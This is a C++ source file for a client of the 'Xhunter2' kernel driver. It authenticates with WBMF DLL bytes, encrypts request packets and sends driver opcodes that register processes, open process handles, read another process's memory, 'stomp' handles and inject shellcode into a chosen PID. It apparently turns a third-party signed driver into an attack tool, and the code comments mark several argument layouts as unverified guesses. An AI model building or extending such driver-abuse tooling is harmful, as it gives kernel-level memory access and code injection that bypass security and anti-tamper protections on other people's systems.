#include "XignDriverInterface.hpp"
#include "WbmfAuth.hpp"
#include "crypto/PacketBuilder.hpp"
#include <cstring>
#include <iostream>
#include <algorithm>
#include <chrono>

#ifdef _WIN32
#include <windows.h>
extern "C" __declspec(dllimport) uint32_t __stdcall NtClose(void* Handle);
#endif

namespace Xign
{
    Xhunter2Driver::Xhunter2Driver()
        : m_authManager(std::make_unique<WbmfAuthManager>())
    {
    }

    Xhunter2Driver::Xhunter2Driver(std::unique_ptr<IWbmfAuth> authManager)
        : m_authManager(std::move(authManager))
    {
        if (!m_authManager)
            m_authManager = std::make_unique<WbmfAuthManager>();
    }

    Xhunter2Driver::~Xhunter2Driver()
    {
        Close();
    }

    bool Xhunter2Driver::Open(const std::vector<uint8_t>& authBlob, const std::wstring& deviceName)
    {
        (void)deviceName;
        if (m_open) return true;

        if (authBlob.empty())
        {
            std::cerr << "[!] Authentication blob (WBMF DLL bytes) is empty.\n";
            return false;
        }

        if (!m_authManager->Initialize(authBlob))
        {
            std::cerr << "[!] WBMF authentication failed.\n";
            return false;
        }

        m_handle = m_authManager->GetDeviceHandle();
        m_wbmfBase = m_authManager->GetMappedBase();
        m_wbmfSize = m_authManager->GetMappedSize();

        if (!m_handle)
        {
            std::cerr << "[!] Valid device handle not acquired from authentication.\n";
            m_authManager->Shutdown();
            return false;
        }

        m_open = true;
        return true;
    }

    void Xhunter2Driver::Close()
    {
        m_open = false;
        if (m_authManager)
        {
            m_authManager->Shutdown();
        }
#ifdef _WIN32
        m_handle = nullptr;
        m_wbmfBase = 0;
        m_wbmfSize = 0;
#endif
    }

    bool Xhunter2Driver::IsReady() const
    {
        // Tests use SetTransport without a device; allow that path.
        return (m_open && m_handle != nullptr) || (m_transport != nullptr);
    }

    // ==========================================================================
    // Transceive — single command round-trip with tracing + response sanity.
    //
    // F2 note: the device is opened with FILE_SYNCHRONIZE_IO_NONALERT, so a
    // synchronous WriteFile should complete when the IRP completes. We still
    // flag all-zero responses ("responseLooksEmpty") because a stale/empty
    // buffer previously masqueraded as status=0 success.
    // ==========================================================================
    bool Xhunter2Driver::Transceive(uint32_t opcode, const std::vector<uint8_t>& inPayload,
                                    const std::vector<uint8_t>& args,
                                    std::vector<uint8_t>& outResponse,
                                    int32_t& outStatus, uint64_t& outValue)
    {
        outStatus = -1;
        outValue = 0;
        outResponse.assign(XH2_RESP_SZ, 0);

        auto req = AxHunterPacketBuilder::BuildRequest(opcode,
                                                       reinterpret_cast<uint64_t>(outResponse.data()),
                                                       args);
        if (inPayload.size() == XH2_WBCC_LEN)
            std::memcpy(&req[XH2_WBCC_OFF], inPayload.data(), XH2_WBCC_LEN);

        if (!AxHunterPacketBuilder::EncryptRequest(req))
            return false;

#ifdef _WIN32
        auto t0 = std::chrono::steady_clock::now();
        bool ok = false;
        if (m_transport)
        {
            ok = m_transport(req, outResponse);
        }
        else if (m_handle)
        {
            DWORD written = 0;
            ok = WriteFile(static_cast<HANDLE>(m_handle), req.data(),
                           static_cast<DWORD>(req.size()), &written, nullptr) != FALSE;
            if (ok && written != req.size())
                ok = false; // short write = protocol desync
        }
        auto t1 = std::chrono::steady_clock::now();
        double ms = std::chrono::duration<double, std::milli>(t1 - t0).count();
#else
        auto t0 = std::chrono::steady_clock::now();
        bool ok = m_transport ? m_transport(req, outResponse) : false;
        auto t1 = std::chrono::steady_clock::now();
        double ms = std::chrono::duration<double, std::milli>(t1 - t0).count();
#endif

        AxHunterPacketBuilder::DecryptResponse(outResponse);
        outStatus = *reinterpret_cast<int32_t*>(&outResponse[36]);
        outValue  = *reinterpret_cast<uint64_t*>(&outResponse[40]);

        if (m_trace)
        {
            bool empty = std::all_of(outResponse.begin(), outResponse.end(),
                                     [](uint8_t b) { return b == 0; });
            CommandTrace tr{ opcode, req.data(), req.size(), outStatus, outValue, ok, empty, ms };
            m_trace(tr);
        }
        return ok;
    }

    bool Xhunter2Driver::SendCommand(uint32_t opcode, const std::vector<uint8_t>& inPayload,
                                     const std::vector<uint8_t>& args,
                                     std::vector<uint8_t>& outResponse,
                                     int32_t& outStatus, uint64_t& outValue)
    {
        return Transceive(opcode, inPayload, args, outResponse, outStatus, outValue);
    }

    // ==========================================================================
    // F1 fix: PID is now packed into the packet args region (XH2_ARG_OFF) and
    // actually transmitted. Previously argBuf was built into a local `req` that
    // SendCommand discarded, so CMD_REGISTER went out with PID = 0.
    // ==========================================================================
    bool Xhunter2Driver::RegisterProcess(uint32_t pid)
    {
        if (!IsReady() || pid == 0) return false;

        auto wbcc = AxHunterPacketBuilder::MakeWbcc(m_wbmfBase);
        auto args = AxHunterPacketBuilder::MakeArgsU32(pid);

        int32_t st = 0; uint64_t val = 0;
        std::vector<uint8_t> resp;

        if (!Transceive(CMD_REGISTER, wbcc, args, resp, st, val)) return false;
        if (st < 0) return false;
        if (!Transceive(CMD_FLAG_30, wbcc, args, resp, st, val)) return false;
        if (st < 0) return false;
        if (!Transceive(CMD_SET_FLAGS, wbcc, args, resp, st, val)) return false;
        return st == 0;
    }

    bool Xhunter2Driver::OpenProcessHandle(uint32_t pid, uint64_t& outHandle)
    {
        outHandle = 0;
        if (!IsReady() || pid == 0) return false;

        auto wbcc = AxHunterPacketBuilder::MakeWbcc(m_wbmfBase);
        auto args = AxHunterPacketBuilder::MakeArgsU32(pid);

        int32_t st = 0; uint64_t val = 0;
        std::vector<uint8_t> resp;

        if (!Transceive(CMD_OPEN_PROC, wbcc, args, resp, st, val)) return false;
        outHandle = val;
        return st == 0;
    }

    // ==========================================================================
    // Extended ops — argument layouts are UNVERIFIED (see header note).
    // ==========================================================================
    bool Xhunter2Driver::ReadRemoteMemory(uint64_t procHandle, uint64_t address, uint32_t size,
                                          std::vector<uint8_t>& out)
    {
        out.clear();
        if (!IsReady()) return false;

        // Best-guess layout: [u64 procHandle][u64 address][u32 size]
        std::vector<uint8_t> args(XH2_REQ_SZ - XH2_ARG_OFF, 0);
        std::memcpy(args.data(), &procHandle, sizeof(procHandle));
        std::memcpy(args.data() + 8, &address, sizeof(address));
        std::memcpy(args.data() + 16, &size, sizeof(size));

        auto wbcc = AxHunterPacketBuilder::MakeWbcc(m_wbmfBase);
        int32_t st = 0; uint64_t val = 0;
        std::vector<uint8_t> resp;
        if (!Transceive(CMD_READ_MEM, wbcc, args, resp, st, val)) return false;
        if (st < 0) return false;

        // Driver may return the data inline in the response or via val;
        // accept either: response[48..] when status==0 and size fits, else val.
        if (size <= XH2_RESP_SZ - 48)
        {
            out.assign(resp.begin() + 48, resp.begin() + 48 + size);
        }
        else if (val)
        {
            // val is treated as a pointer to a driver-allocated buffer only
            // meaningful in-kernel; surfaced here for future transport work.
            const uint8_t* p = reinterpret_cast<const uint8_t*>(&val);
            out.assign(p, p + sizeof(val));
        }
        return !out.empty();
    }

    bool Xhunter2Driver::StompKill(uint64_t handle)
    {
        if (!IsReady()) return false;

        // Best-guess layout: [u64 handle]
        std::vector<uint8_t> args(XH2_REQ_SZ - XH2_ARG_OFF, 0);
        std::memcpy(args.data(), &handle, sizeof(handle));

        auto wbcc = AxHunterPacketBuilder::MakeWbcc(m_wbmfBase);
        int32_t st = 0; uint64_t val = 0;
        std::vector<uint8_t> resp;
        return Transceive(CMD_HANDLE_STOMP, wbcc, args, resp, st, val) && st == 0;
    }

    bool Xhunter2Driver::KernelInject(uint64_t pid, const std::vector<uint8_t>& shellcode)
    {
        if (!IsReady() || shellcode.empty()) return false;

        // Best-guess layout: [u32 pid][u32 size][payload...]
        std::vector<uint8_t> args(XH2_REQ_SZ - XH2_ARG_OFF, 0);
        uint32_t pid32 = static_cast<uint32_t>(pid);
        uint32_t size = static_cast<uint32_t>(shellcode.size());
        std::memcpy(args.data(), &pid32, sizeof(pid32));
        std::memcpy(args.data() + 4, &size, sizeof(size));
        std::memcpy(args.data() + 8, shellcode.data(),
                    (std::min)(size, static_cast<uint32_t>(args.size() - 8)));

        auto wbcc = AxHunterPacketBuilder::MakeWbcc(m_wbmfBase);
        int32_t st = 0; uint64_t val = 0;
        std::vector<uint8_t> resp;

        if (!Transceive(CMD_INJECT_INIT, wbcc, args, resp, st, val)) return false;
        if (st < 0) return false;
        return Transceive(CMD_INJECT, wbcc, args, resp, st, val) && st == 0;
    }
}